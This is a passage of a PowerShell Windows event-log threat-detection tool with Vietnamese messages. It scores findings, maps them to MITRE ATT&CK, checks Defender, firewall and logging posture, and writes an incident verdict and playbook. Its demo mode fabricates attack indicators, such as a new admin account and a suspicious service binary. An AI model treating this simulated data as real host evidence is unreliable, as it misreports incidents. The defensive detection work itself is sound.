                    Fingerprint    = $fpLow
                    RuleId         = "WLC-BF-LOW"
                    Severity       = "Low"
                    Tactic         = "Credential Access"
                    Mitre          = "T1110"
                    Title          = "Ghi nhận $($g.Count) lần đăng nhập thất bại: $($g.User)"
                    Description    = "Có $($g.Count) lần nhập sai mật khẩu cho '$($g.User)' từ '$($g.Ip)' (dưới ngưỡng Brute-Force $BruteForceThreshold)."
                    WhenNormal     = "Rất phổ biến do gõ nhầm mật khẩu, quên tắt CapsLock hoặc lưu sai mật khẩu kết nối mạng nội bộ."
                    WhenDanger     = "Đáng chú ý nếu nguồn IP lạ bên ngoài tiếp tục dò thêm nhiều lần hoặc xuất hiện kèm đăng nhập thành công ngay sau đó."
                    Evidence       = $bfEvText
                    DecodedCommand = $null
                    Remediation    = "Theo dõi nếu tiếp tục tăng hoặc đến từ IP lạ."
                    TimeUtc        = $g.LastUtc
                    TimeLocal      = $bfLocal
                    Count          = $g.Count
                    EventId        = 4625
                    Channel        = "Security"
                    Status         = $stLow
                    Entities       = @(@{ Type = "User"; Value = $g.User }, @{ Type = "IP"; Value = $g.Ip })
                })
        }
    }

    $sortedFindings = @($findings | Sort-Object @{ Expression = { $sevOrder[$_.Severity] }; Descending = $true }, @{ Expression = { $_.TimeUtc }; Descending = $true })

    # Exclude FalsePositive / Resolved findings from penalty score
    $activeFindings = @($sortedFindings | Where-Object { $_.Status -notin @("FalsePositive", "Resolved") })
    $critCount = @($activeFindings | Where-Object { $_.Severity -eq "Critical" }).Count
    $highCount = @($activeFindings | Where-Object { $_.Severity -eq "High" }).Count
    $medCount  = @($activeFindings | Where-Object { $_.Severity -eq "Medium" }).Count
    $lowCount  = @($activeFindings | Where-Object { $_.Severity -eq "Low" }).Count

    $score = 100 - ($critCount * 30) - ($highCount * 14) - ($medCount * 5) - ($lowCount * 1)
    if ($score -lt 0) { $score = 0 }
    $riskStatus = if ($critCount -gt 0 -or $score -lt 50) { "NGUY HIỂM" } elseif ($highCount -gt 0 -or $score -lt 80) { "CẦN CHÚ Ý" } else { "AN TOÀN" }

    # Build MITRE ATT&CK Kill-Chain Heatmap Matrix (from active findings only — exclude FalsePositive/Resolved!)
    $tacticOrder = @("Initial Access", "Execution", "Persistence", "Privilege Escalation", "Defense Evasion", "Credential Access", "Lateral Movement", "Command and Control", "Impact")
    $mitreMatrix = @(foreach ($tac in $tacticOrder) {
            $tacFindings = @($activeFindings | Where-Object { $_.Tactic -eq $tac -and $_.Mitre })
            $techGroups = @($tacFindings | Group-Object Mitre | ForEach-Object {
                    $maxSev = ($_.Group | Sort-Object @{ Expression = { $sevOrder[$_.Severity] }; Descending = $true } | Select-Object -First 1).Severity
                    [pscustomobject]@{
                        Technique = $_.Name
                        Count     = $_.Count
                        Severity  = $maxSev
                        Sample    = $_.Group[0].Title
                    }
                })
            [pscustomobject]@{
                Tactic     = $tac
                HitCount   = $tacFindings.Count
                Techniques = $techGroups
            }
        })

    # Convert entity maps to sorted arrays (Entity Pivot + Rarity Stacking — explicit scriptblock for Hashtable values!)
    function Format-EntityList($Map, [string]$Type) {
        return @($Map.Values | Sort-Object @{ Expression = { [int]$_.Alerts }; Descending = $true }, @{ Expression = { [int]$_.Count }; Descending = $false } | Select-Object -First 40 | ForEach-Object {
                [pscustomobject]@{
                    Type   = $Type
                    Name   = $_.Name
                    Count  = [int]$_.Count
                    Alerts = [int]$_.Alerts
                    Rules  = $_.Rules.ToArray()
                }
            })
    }

    $rarityProcesses = @($entityProcs.Values | Sort-Object @{ Expression = { [int]$_.Count }; Descending = $false }, @{ Expression = { [int]$_.Alerts }; Descending = $true } | Select-Object -First 15 | ForEach-Object { [pscustomobject]@{ Category = "Process"; Name = $_.Name; Count = [int]$_.Count; Alerts = [int]$_.Alerts } })
    $rarityServices  = @($entitySvcs.Values  | Sort-Object @{ Expression = { [int]$_.Count }; Descending = $false }, @{ Expression = { [int]$_.Alerts }; Descending = $true } | Select-Object -First 10 | ForEach-Object { [pscustomobject]@{ Category = "Service"; Name = $_.Name; Count = [int]$_.Count; Alerts = [int]$_.Alerts } })
    $rarityIps       = @($entityIps.Values   | Sort-Object @{ Expression = { [int]$_.Count }; Descending = $false }, @{ Expression = { [int]$_.Alerts }; Descending = $true } | Select-Object -First 10 | ForEach-Object { [pscustomobject]@{ Category = "Source IP"; Name = $_.Name; Count = [int]$_.Count; Alerts = [int]$_.Alerts } })
    $rarityUsers     = @($entityUsers.Values | Sort-Object @{ Expression = { [int]$_.Count }; Descending = $false }, @{ Expression = { [int]$_.Alerts }; Descending = $true } | Select-Object -First 10 | ForEach-Object { [pscustomobject]@{ Category = "User"; Name = $_.Name; Count = [int]$_.Count; Alerts = [int]$_.Alerts } })

    $timelineArr = @($timelineMap.Keys | Sort-Object | ForEach-Object { [pscustomobject]@{ Bucket = $_; Total = $timelineMap[$_].Total; Alerts = $timelineMap[$_].Alerts } })
    $channelArr  = @($channelCounts.Keys | Sort-Object | ForEach-Object { [pscustomobject]@{ Channel = $_; Count = $channelCounts[$_] } })

    $reportObj = [pscustomobject]@{
        ScannedAtUtc     = [DateTime]::UtcNow.ToString("o")
        ScannedAtLocal   = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
        Computer         = $env:COMPUTERNAME
        SourceLabel      = $SourceLabel
        HoursWindow      = $HoursWindow
        RulesLoaded      = $rules.Count
        TotalEvents      = $enrichedEvents.Count
        SecurityScore    = $score
        RiskStatus       = $riskStatus
        CriticalCount    = $critCount
        HighCount        = $highCount
        MediumCount      = $medCount
        LowCount         = $lowCount
        LogonSuccess     = $logonOk
        LogonFailed      = $logonFail
        Findings         = $sortedFindings
        MitreMatrix      = $mitreMatrix
        ProcessTree      = @($procTreeNodes.ToArray() | Select-Object -First 120)
        Entities         = [pscustomobject]@{
            Users     = Format-EntityList $entityUsers "User"
            IPs       = Format-EntityList $entityIps "IP"
            Processes = Format-EntityList $entityProcs "Process"
            Services  = Format-EntityList $entitySvcs "Service"
        }
        RarityStack      = @($rarityProcesses + $rarityServices + $rarityIps + $rarityUsers)
        Timeline         = $timelineArr
        ChannelBreakdown = $channelArr
        Events           = @($enrichedEvents | Sort-Object TimeCreatedUtc -Descending | Select-Object -First 400)
    }
    $verdict = New-WinLogIncidentVerdict -ScanReport $reportObj -IsAdmin $true -IsDemo $false -SkippedChannels @()
    $reportObj | Add-Member -NotePropertyName "Verdict" -NotePropertyValue $verdict -Force
    return $reportObj
}

# ---- Real Host Security Posture, System Health & Privilege Reality (Zero Guessing) ----
function global:Get-WinLogHostReality {
    param(
        [array]$Events = @(),
        [int]$Hours = 24,
        [bool]$IsAdmin = $false,
        [bool]$IsDemo = $false,
        [bool]$IsOffline = $false,
        [Nullable[DateTime]]$StartTimeUtc = $null,
        [Nullable[DateTime]]$EndTimeUtc = $null
    )

    if ($IsDemo) {
        return [pscustomobject]@{
            Mode         = "Demo"
            Health       = [pscustomobject]@{
                ErrorCount              = 3
                WarningCount            = 5
                UnexpectedShutdownCount = 0
                TopIssues               = @(
                    [pscustomobject]@{ Provider = "Microsoft-Windows-Windows Defender"; Count = 1; Sample = "Real-time protection disabled (Event 5001)" }
                    [pscustomobject]@{ Provider = "Microsoft-Windows-Security-Auditing"; Count = 7; Sample = "7 lần đăng nhập sai (Event 4625) từ 185.220.101.42" }
                )
            }
            Privilege    = [pscustomobject]@{
                AdminCount         = 3
                AdminNames         = @("DEMO-WKST01\Administrator", "DEMO-WKST01\j.doe", "DEMO-WKST01\svc_backup (MỚI TẠO!)")
                AdminReadable      = $true
                RunKeysCount       = 6
                ScheduledTasksCount = 4
                NonSystemSvcsCount = 12
                RiskyStartupCount  = 1
                RiskyItems         = @("Service: WinUpdateHelperSvc -> C:\Users\Public\Temp\winupd.exe")
            }
            Posture      = [pscustomobject]@{
                DefenderStatus    = "ĐANG TẮT (Event 5001)"
                DefenderState     = "bad"
                FirewallStatus    = "Đang BẬT (3/3 profile)"
                FirewallState     = "ok"
                SecurityChannelOk = $true
                AuditCmdLine4688  = $true
                PsScriptBlock4104 = $true
                SysmonInstalled   = $false
                VisibilityPct     = 75
                VisibilitySummary = "Mô phỏng đầy đủ nguồn log Security + PowerShell + 4688 CommandLine (75% — không cần Sysmon cho kịch bản Demo)."
            }
        }
    }

    # 1. System & Application Stability from scanned events (plus recent System/App Errors on live host)
    $errCount = 0
    $warnCount = 0
    $shutdownCount = 0
    $providerErrMap = @{}

    $healthSource = [System.Collections.Generic.List[object]]::new()
    foreach ($e in @($Events)) { if ($null -ne $e) { $healthSource.Add($e) } }

    if (-not $IsOffline -and ($Hours -gt 0 -or $null -ne $StartTimeUtc)) {
        $endUtc = if ($null -ne $EndTimeUtc) {
            $eDt = [DateTime]$EndTimeUtc
            if ($eDt.Kind -eq [DateTimeKind]::Unspecified) { [DateTime]::SpecifyKind($eDt, [DateTimeKind]::Utc) } else { $eDt.ToUniversalTime() }
        }
        else { [DateTime]::UtcNow }
        $startUtc = if ($null -ne $StartTimeUtc) {
            $sDt = [DateTime]$StartTimeUtc
            if ($sDt.Kind -eq [DateTimeKind]::Unspecified) { [DateTime]::SpecifyKind($sDt, [DateTimeKind]::Utc) } else { $sDt.ToUniversalTime() }
        }
        else { $endUtc.AddHours(-$Hours) }
        $msStart = $startUtc.ToString("yyyy-MM-ddTHH:mm:ss.fffZ")
        $msEnd = $endUtc.ToString("yyyy-MM-ddTHH:mm:ss.fffZ")
        $errXpath = "*[System[(Level=1 or Level=2 or Level=3) and TimeCreated[@SystemTime>='$msStart' and @SystemTime<='$msEnd']]]"
        foreach ($hCh in @("Application", "System")) {
            if (-not (Test-WinLogChannel -Channel $hCh)) { continue }
            $rdr = $null
            try {
                $q = [System.Diagnostics.Eventing.Reader.EventLogQuery]::new($hCh, [System.Diagnostics.Eventing.Reader.PathType]::LogName, $errXpath)
                $q.ReverseDirection = $true
                $rdr = [System.Diagnostics.Eventing.Reader.EventLogReader]::new($q)
                $cnt = 0
                while ($cnt -lt 150) {
                    $rec = $rdr.ReadEvent()
                    if ($null -eq $rec) { break }
                    try {
                        $lvl = [int]$rec.Level
                        if ($lvl -in @(1, 2)) {
                            $errCount++
                            $prov = if ($rec.ProviderName) { [string]$rec.ProviderName } else { $hCh }
                            if (-not $providerErrMap.ContainsKey($prov)) {
                                $providerErrMap[$prov] = @{ Provider = $prov; Count = 0; Sample = "Event $($rec.Id) ($hCh)" }
                            }
                            $providerErrMap[$prov].Count++
                        }
                        elseif ($lvl -eq 3) { $warnCount++ }
                        if ([int]$rec.Id -eq 6008) { $shutdownCount++ }
                        $cnt++
                    }
                    finally {
                        try { $rec.Dispose() } catch { Write-Verbose $_.Exception.Message }
                    }
                }
            }
            catch { Write-Verbose "HostReality health read ($hCh): $($_.Exception.Message)" }
            finally { if ($null -ne $rdr) { $rdr.Dispose() } }
        }
    }
    else {
        foreach ($ev in $healthSource) {
            $lvlStr = [string]$ev.LevelDisplayName
            if (-not $lvlStr) { $lvlStr = [string]$ev.Level }
            if ($lvlStr -match '(?i)^(Error|Critical|1|2)$') {
                $errCount++
                $prov = if ($ev.ProviderName) { [string]$ev.ProviderName } else { [string]$ev.Channel }
                if (-not $providerErrMap.ContainsKey($prov)) {
                    $providerErrMap[$prov] = @{ Provider = $prov; Count = 0; Sample = "Event $($ev.EventId) ($($ev.Channel))" }
                }
                $providerErrMap[$prov].Count++
            }
            elseif ($lvlStr -match '(?i)^(Warning|3)$') { $warnCount++ }
            if ([int]$ev.EventId -eq 6008) { $shutdownCount++ }
        }
    }

    $topIssues = @($providerErrMap.Values | Sort-Object @{ Expression = { [int]$_.Count }; Descending = $true } | Select-Object -First 4 | ForEach-Object {
            [pscustomobject]@{ Provider = $_.Provider; Count = [int]$_.Count; Sample = $_.Sample }
        })

    # 2. Live Privilege & Startup Reality (fast local snapshot on live scan; omitted on offline EVTX from another host)
    $privObj = [pscustomobject]@{
        AdminCount          = 0
        AdminNames          = @()
        AdminReadable       = $false
        RunKeysCount        = 0
        ScheduledTasksCount = 0
        NonSystemSvcsCount  = 0
        RiskyStartupCount   = 0
        RiskyItems          = @()
    }
    if (-not $IsOffline) {
        $snap = Get-WinLogPersistenceSnapshot
        $riskyList = [System.Collections.Generic.List[string]]::new()
        foreach ($rk in @($snap.RunKeys | Where-Object { $_.Risk -eq "High" })) { $riskyList.Add("RunKey: $($rk.Name) -> $($rk.Command)") }
        foreach ($tk in @($snap.ScheduledTasks | Where-Object { $_.Risk -eq "High" })) { $riskyList.Add("Task: $($tk.Name) -> $($tk.Action)") }
        foreach ($sv in @($snap.NonSystemSvcs | Where-Object { $_.Risk -eq "High" })) { $riskyList.Add("Service: $($sv.Name) -> $($sv.PathName)") }
        $privObj = [pscustomobject]@{
            AdminCount          = @($snap.LocalAdmins).Count
            AdminNames          = @($snap.LocalAdmins)
            AdminReadable       = [bool](@($snap.LocalAdmins).Count -gt 0)
            RunKeysCount        = @($snap.RunKeys).Count
            ScheduledTasksCount = @($snap.ScheduledTasks).Count
            NonSystemSvcsCount  = @($snap.NonSystemSvcs).Count
            RiskyStartupCount   = $riskyList.Count
            RiskyItems          = @($riskyList.ToArray() | Select-Object -First 5)
        }
    }

    # 3. Real Windows Security & Telemetry Posture (Registry + Service + MpComputerStatus — NO GUESSING!)
    $defStatus = "Không rõ"
    $defState = "unknown"
    $fwStatus = "Không rõ"
    $fwState = "unknown"
    $audit4688 = $false
    $ps4104 = $false
    $sysmonOk = $false

    if (-not $IsOffline) {
        # 3a. Defender Real-Time: check WinDefend running + Get-MpComputerStatus (works non-admin!) + GPO/Defender registry fallback
        try {
            $wdSvc = Get-Service -Name "WinDefend" -ErrorAction SilentlyContinue
            $wdRunning = ($null -ne $wdSvc -and $wdSvc.Status -eq "Running")
            $mpChecked = $false
            if (Get-Command Get-MpComputerStatus -ErrorAction SilentlyContinue) {
                try {
                    $mp = Get-MpComputerStatus -ErrorAction Stop
                    if ($null -ne $mp -and $null -ne $mp.RealTimeProtectionEnabled) {
                        $mpChecked = $true
                        if ($mp.RealTimeProtectionEnabled -and $wdRunning) {
                            $defStatus = "Đang BẬT"
                            $defState = "ok"
                        }
                        else {
                            $defStatus = "ĐANG TẮT"
                            $defState = "bad"
                        }
                    }
                }
                catch { Write-Verbose "Get-MpComputerStatus fallback: $($_.Exception.Message)" }
            }
            if (-not $mpChecked) {
                $polDisRt = (Get-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" -Name "DisableRealtimeMonitoring" -ErrorAction SilentlyContinue).DisableRealtimeMonitoring
                $polDisAs = (Get-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender" -Name "DisableAntiSpyware" -ErrorAction SilentlyContinue).DisableAntiSpyware
                $regDisRt = (Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection" -Name "DisableRealtimeMonitoring" -ErrorAction SilentlyContinue).DisableRealtimeMonitoring
                if ($polDisRt -eq 1 -or $polDisAs -eq 1 -or $regDisRt -eq 1 -or -not $wdRunning) {
                    $defStatus = if (-not $wdRunning) { "ĐANG TẮT (Dịch vụ WinDefend dừng)" } else { "ĐANG TẮT" }
                    $defState = "bad"
                }
                elseif ($wdRunning) {
                    $defStatus = "Đang BẬT"
                    $defState = "ok"
                }
            }
        }
        catch { Write-Verbose $_.Exception.Message }

        # 3b. Windows Firewall: verify mpssvc Running + check all 3 profiles (Domain/Private/Public) with GPO precedence
        try {
            $fwSvc = Get-Service -Name "mpssvc" -ErrorAction SilentlyContinue
            $fwRunning = ($null -ne $fwSvc -and $fwSvc.Status -eq "Running")
            if (-not $fwRunning) {
                $fwStatus = "ĐANG TẮT (Dịch vụ mpssvc dừng)"
                $fwState = "bad"
            }
            else {
                $profiles = @("DomainProfile", "StandardProfile", "PublicProfile")
                $onCount = 0
                $checkedCount = 0
                foreach ($pf in $profiles) {
                    $polVal = (Get-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\WindowsFirewall\$pf" -Name "EnableFirewall" -ErrorAction SilentlyContinue).EnableFirewall
                    $stdVal = (Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\$pf" -Name "EnableFirewall" -ErrorAction SilentlyContinue).EnableFirewall
                    $eff = if ($null -ne $polVal) { $polVal } else { $stdVal }
                    if ($null -ne $eff) {
                        $checkedCount++
                        if ([int]$eff -eq 1) { $onCount++ }
                    }
                }
                if ($checkedCount -gt 0) {
                    if ($onCount -eq $checkedCount) {
                        $fwStatus = "Đang BẬT ($onCount/$checkedCount profile)"
                        $fwState = "ok"
                    }
                    elseif ($onCount -gt 0) {
                        $fwStatus = "Bật một phần ($onCount/$checkedCount profile)"
                        $fwState = "warn"
                    }
                    else {
                        $fwStatus = "ĐANG TẮT (0/$checkedCount profile)"
                        $fwState = "bad"
                    }
                }
            }
        }
        catch { Write-Verbose $_.Exception.Message }

        # 3c. Audit 4688 CommandLine Registry check
        try {
            $cmdVal = (Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit" -Name "ProcessCreationIncludeCmdLine_Enabled" -ErrorAction SilentlyContinue).ProcessCreationIncludeCmdLine_Enabled
            $audit4688 = ($cmdVal -eq 1)
        }
        catch { $audit4688 = $false }

        # 3d. PowerShell ScriptBlock Logging (check BOTH PS 5.1 & PS 7/Core policies)
        try {
            $sb51 = (Get-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -ErrorAction SilentlyContinue).EnableScriptBlockLogging
            $sbCore = (Get-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\PowerShellCore\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -ErrorAction SilentlyContinue).EnableScriptBlockLogging
            $ps4104 = ($sb51 -eq 1 -or $sbCore -eq 1)
        }
        catch { $ps4104 = $false }

        # 3e. Sysmon presence
        $sysmonOk = Test-WinLogChannel -Channel "Microsoft-Windows-Sysmon/Operational"
    }

    $visPoints = 0
    if ($IsAdmin) { $visPoints += 35 }
    if ($audit4688) { $visPoints += 25 }
    if ($ps4104) { $visPoints += 20 }
    if ($sysmonOk) { $visPoints += 20 }
    if ($IsOffline) { $visPoints = 100 }

    $visSummary = if ($IsOffline) {
        "Đang phân tích file .evtx offline — phạm vi phụ thuộc vào các sự kiện có sẵn bên trong file."
    }
    elseif ($visPoints -ge 80) {
        "Độ phủ giám sát cao ($visPoints%) — công cụ nhìn thấy đầy đủ các kênh bảo mật trọng yếu."
    }
    elseif ($visPoints -ge 35) {
        "Độ phủ giám sát trung bình ($visPoints%) — đã đọc được kênh Security nhưng vẫn thiếu một số nhật ký chuyên sâu (4688 CommandLine / PS 4104 / Sysmon)."
    }
    else {
        "Độ phủ giám sát thấp ($visPoints%) — mới xem được System/Application/PowerShell mặc định; chưa mở kênh Security (cần Admin) nên không thể kết luận an toàn 100%."
    }

    return [pscustomobject]@{
        Mode      = if ($IsOffline) { "Offline" } else { "Live" }
        Health    = [pscustomobject]@{
            ErrorCount              = $errCount
            WarningCount            = $warnCount
            UnexpectedShutdownCount = $shutdownCount
            TopIssues               = $topIssues
        }
        Privilege = $privObj
        Posture   = [pscustomobject]@{
            DefenderStatus    = $defStatus
            DefenderState     = $defState
            FirewallStatus    = $fwStatus
            FirewallState     = $fwState
            SecurityChannelOk = [bool]$IsAdmin
            AuditCmdLine4688  = [bool]$audit4688
            PsScriptBlock4104 = [bool]$ps4104
            SysmonInstalled   = [bool]$sysmonOk
            VisibilityPct     = $visPoints
            VisibilitySummary = $visSummary
        }
    }
}

# ---- Executive Incident Verdict, Attack Story, Blind-Spot Honesty & Action Playbook ----
function global:New-WinLogIncidentVerdict {
    param(
        [Parameter(Mandatory)]$ScanReport,
        [bool]$IsAdmin = $false,
        [bool]$IsDemo = $false,
        [string[]]$SkippedChannels = @(),
        $HostReality = $null
    )

    $activeFindings = @($ScanReport.Findings | Where-Object { $_.Status -notin @("FalsePositive", "Resolved") })
    $critCount = @($activeFindings | Where-Object { $_.Severity -eq "Critical" }).Count
    $highCount = @($activeFindings | Where-Object { $_.Severity -eq "High" }).Count
    $medCount  = @($activeFindings | Where-Object { $_.Severity -eq "Medium" }).Count
    $lowCount  = @($activeFindings | Where-Object { $_.Severity -eq "Low" }).Count
    # Only count Critical/High/Medium active findings toward Kill-Chain multi-stage escalation (never let 3 benign Low events trigger CRITICAL!)
    $seriousActiveFindings = @($activeFindings | Where-Object { $_.Severity -in @("Critical", "High", "Medium") })
    $activeTacticCount = @($seriousActiveFindings | Where-Object { $_.Tactic } | Select-Object -ExpandProperty Tactic -Unique).Count

    # 1. Assess Blind Spots from REAL HostReality Registry/OS posture when available
    $blindSpots = [System.Collections.Generic.List[string]]::new()
    $seenChannels = @($ScanReport.ChannelBreakdown | ForEach-Object { [string]$_.Channel })
    $isOffline = ([string]$ScanReport.SourceLabel) -like "Offline EVTX*"

    if (-not $IsDemo) {
        if (-not $isOffline) {
            if (-not $IsAdmin -or ($SkippedChannels -join " ") -match "Security") {
                $blindSpots.Add("Thiếu kênh Security (chưa chạy quyền Administrator) -> KHÔNG thấy Brute-Force 4625, đăng nhập RDP 4624, tạo User 4720, thêm nhóm Admin 4732 hay xóa Log 1102.")
            }
            if ($null -ne $HostReality -and $null -ne $HostReality.Posture) {
                if (-not $HostReality.Posture.AuditCmdLine4688) {
                    $blindSpots.Add("Windows đang TẮT ghi dòng lệnh tiến trình (Registry ProcessCreationIncludeCmdLine_Enabled) -> khó phát hiện lệnh CMD/LOLBin ẩn trong Event 4688.")
                }
                if (-not $HostReality.Posture.PsScriptBlock4104) {
                    $blindSpots.Add("Chưa bật PowerShell ScriptBlock Logging toàn phần (Event 4104) -> Windows chỉ tự ghi các block nghi ngờ mặc định.")
                }
                if (-not $HostReality.Posture.SysmonInstalled) {
                    $blindSpots.Add("Chưa cài Sysmon trên máy -> không thấy kết nối mạng của script (Sysmon 3) hoặc tiêm mã tiến trình (Sysmon 8).")
                }
            }
            else {
                if (-not ($seenChannels -contains "Microsoft-Windows-Sysmon/Operational")) {
                    $blindSpots.Add("Chưa có Sysmon trên máy -> khó thấy kết nối mạng của script (Sysmon 3) hoặc tiêm mã tiến trình (Sysmon 8).")
                }
                if (@($ScanReport.ProcessTree).Count -eq 0) {
                    $blindSpots.Add("Không có sự kiện tạo tiến trình kèm CommandLine (Event 4688 / Sysmon 1) trong bộ log này -> chưa dựng được Cây Tiến trình.")
                }
            }
        }
        elseif (@($ScanReport.ProcessTree).Count -eq 0) {
            $blindSpots.Add("File .evtx này không chứa sự kiện tạo tiến trình (Event 4688 / Sysmon 1) -> chưa dựng được Cây Tiến trình.")
        }
    }

    $confidenceLevel = if ($IsDemo) {
        "Mô phỏng đầy đủ nguồn log (Demo)"
    }
    elseif ($blindSpots.Count -eq 0) {
        "Cao (đầy đủ nguồn log chính)"
    }
    elseif ($blindSpots.Count -eq 1) {
        "Trung bình (còn 1 điểm mù)"
    }
    else {
        "Thấp ($($blindSpots.Count) điểm mù dữ liệu)"
    }

    # 2. Final Human-Readable Verdict (requires real High/Critical evidence for CRITICAL Kill-Chain!)
    $level = "OK"
    $headline = ""
    $explanation = ""

    if (($activeTacticCount -ge 3 -and ($critCount -ge 1 -or $highCount -ge 2)) -or ($critCount -ge 2 -and $activeTacticCount -ge 2)) {
        $level = "CRITICAL"
        $headline = "PHÁT HIỆN DẤU HIỆU XÂM NHẬP ĐA GIAI ĐOẠN ($activeTacticCount/9 bước Kill Chain) — MỨC ĐỘ KHẨN CẤP"
        $explanation = "Nhiều kỹ thuật tấn công khác nhau cùng xảy ra liên tiếp trên cùng một máy ($critCount Critical, $highCount High). Khả năng báo động giả rất thấp — cần cách ly và xử lý theo đúng thứ tự Playbook bên dưới."
    }
    elseif ($critCount -ge 1 -or $highCount -ge 2) {
        $level = "HIGH"
        $headline = "PHÁT HIỆN HÀNH VI NGUY HIỂM CẦN XÁC MINH NGAY ($critCount Critical, $highCount High)"
        $explanation = "Có cảnh báo mức cao/nghiêm trọng nhưng chưa thấy đủ chuỗi xâm nhập nhiều bước. Hãy đối chiếu mục 'Khi nào bình thường / Khi nào nguy hiểm' bên dưới để phân biệt tấn công thật hay thao tác quản trị hợp lệ."
    }
    elseif ($highCount -eq 1 -or $medCount -ge 1 -or $lowCount -ge 15) {
        $level = "MEDIUM"
        $headline = "CÓ $($activeFindings.Count) CẢNH BÁO CẦN CHÚ Ý (CÓ THỂ LÀ NHIỄU HỢP LỆ)"
        $explanation = "Thường gặp khi vừa cài phần mềm mới, cập nhật ứng dụng hoặc chạy công cụ quản trị. Nếu xác nhận là phần mềm quen thuộc, hãy đánh dấu Báo động giả hoặc thêm vào Allowlist."
    }
    elseif ($blindSpots.Count -gt 0) {
        $level = "BLINDSPOT"
        $headline = "CHƯA PHÁT HIỆN TẤN CÔNG — NHƯNG DỮ LIỆU CHƯA ĐẦY ĐỦ (CÓ ĐIỂM MÙ)"
        $explanation = "Các nguồn log đã đọc đều sạch ($($ScanReport.TotalEvents) sự kiện), tuy nhiên máy đang thiếu nguồn log quan trọng nên KHÔNG THỂ khẳng định an toàn 100%. Hãy xem Bức tranh Thực tế của Máy bên dưới."
    }
    else {
        $level = "OK"
        $headline = "MÁY TÍNH ỔN ĐỊNH — KHÔNG PHÁT HIỆN DẤU HIỆU TẤN CÔNG"
        $explanation = "Toàn bộ $($ScanReport.TotalEvents) sự kiện đã phân tích trên các kênh chính đều ở mức bình thường. Không có hành động khẩn cấp nào cần thực hiện."
    }

    # 3. Extract Top Suspects (IPs, Users, Processes, Services with alerts)
    $suspectIps   = @($ScanReport.Entities.IPs | Where-Object { $_.Alerts -gt 0 -and $_.Name -notin @("127.0.0.1", "::1", "Local", "-") } | Select-Object -First 3)
    $suspectUsers = @($ScanReport.Entities.Users | Where-Object { $_.Alerts -gt 0 -and $_.Name -notmatch '^(SYSTEM|LOCAL SERVICE|NETWORK SERVICE|Administrators)$' } | Select-Object -First 4)
    $suspectProcs = @($ScanReport.Entities.Processes | Where-Object { $_.Alerts -gt 0 } | Select-Object -First 4)
    $suspectSvcs  = @($ScanReport.Entities.Services | Where-Object { $_.Alerts -gt 0 } | Select-Object -First 3)

    $suspects = [System.Collections.Generic.List[object]]::new()
    foreach ($x in $suspectIps)   { $suspects.Add([pscustomobject]@{ Type = "IP nguồn"; Value = $x.Name; Alerts = $x.Alerts }) }
    foreach ($x in $suspectUsers) { $suspects.Add([pscustomobject]@{ Type = "Tài khoản"; Value = $x.Name; Alerts = $x.Alerts }) }
    foreach ($x in $suspectSvcs)  { $suspects.Add([pscustomobject]@{ Type = "Service"; Value = $x.Name; Alerts = $x.Alerts }) }
    foreach ($x in $suspectProcs) { $suspects.Add([pscustomobject]@{ Type = "Tiến trình"; Value = $x.Name; Alerts = $x.Alerts }) }

    # 4. Synthesize Plain-Vietnamese Attack Story (Chronological by Kill-Chain Stage)
    $storySteps = [System.Collections.Generic.List[object]]::new()

    $stageAccess = @($activeFindings | Where-Object { $_.Tactic -in @("Initial Access", "Credential Access", "Lateral Movement") })
    if ($stageAccess.Count -gt 0) {
        $parts = [System.Collections.Generic.List[string]]::new()
        $bf = $stageAccess | Where-Object { $_.RuleId -eq "WLC-BF-001" } | Select-Object -First 1
        if ($bf) { $parts.Add("Dò mật khẩu / Brute-Force ($($bf.Evidence))") }
        $rdp = $stageAccess | Where-Object { $_.RuleId -eq "WLC-019" } | Select-Object -First 1
        if ($rdp) { $parts.Add("Có phiên đăng nhập từ xa RDP thành công ($($rdp.Evidence))") }
        $office = $stageAccess | Where-Object { $_.RuleId -eq "WLC-008" } | Select-Object -First 1
        if ($office) { $parts.Add("Ứng dụng văn phòng/trình duyệt sinh ra trình dòng lệnh đáng ngờ (nghi ngờ tài liệu chứa Macro/Exploit)") }
        if ($parts.Count -eq 0) { $parts.Add(($stageAccess | Select-Object -First 2 | ForEach-Object { $_.Title }) -join "; ") }
        $storySteps.Add([pscustomobject]@{ Stage = "1. Xâm nhập & Truy cập"; Detail = ($parts -join ". ") })
    }

    $stageExec = @($activeFindings | Where-Object { $_.Tactic -in @("Execution", "Command and Control") })
    if ($stageExec.Count -gt 0) {
        $parts = [System.Collections.Generic.List[string]]::new()
        $dec = $stageExec | Where-Object { -not [string]::IsNullOrWhiteSpace($_.DecodedCommand) } | Select-Object -First 1
        if ($dec) {
            $shortDec = if ($dec.DecodedCommand.Length -gt 130) { $dec.DecodedCommand.Substring(0, 130) + "..." } else { $dec.DecodedCommand }
            $parts.Add("Chạy lệnh PowerShell mã hóa Base64 -> nội dung thật sau giải mã: '$shortDec'")
        }
        $cradle = $stageExec | Where-Object { $_.RuleId -eq "WLC-005" } | Select-Object -First 1
        if ($cradle -and -not $dec) { $parts.Add("PowerShell tải và thực thi mã trực tiếp từ mạng (Download Cradle)") }
        if ($parts.Count -eq 0) { $parts.Add(($stageExec | Select-Object -First 2 | ForEach-Object { $_.Title }) -join "; ") }
        $storySteps.Add([pscustomobject]@{ Stage = "2. Thực thi mã / Lệnh"; Detail = ($parts -join ". ") })
    }

    $stagePersist = @($activeFindings | Where-Object { $_.Tactic -in @("Persistence", "Privilege Escalation") })
    if ($stagePersist.Count -gt 0) {
        $parts = [System.Collections.Generic.List[string]]::new()
        $svc = $stagePersist | Where-Object { $_.RuleId -eq "WLC-012" } | Select-Object -First 1
        if ($svc) { $parts.Add("Cài đặt Windows Service đáng ngờ ($($svc.Evidence))") }
        $usr = $stagePersist | Where-Object { $_.RuleId -eq "WLC-014" } | Select-Object -First 1
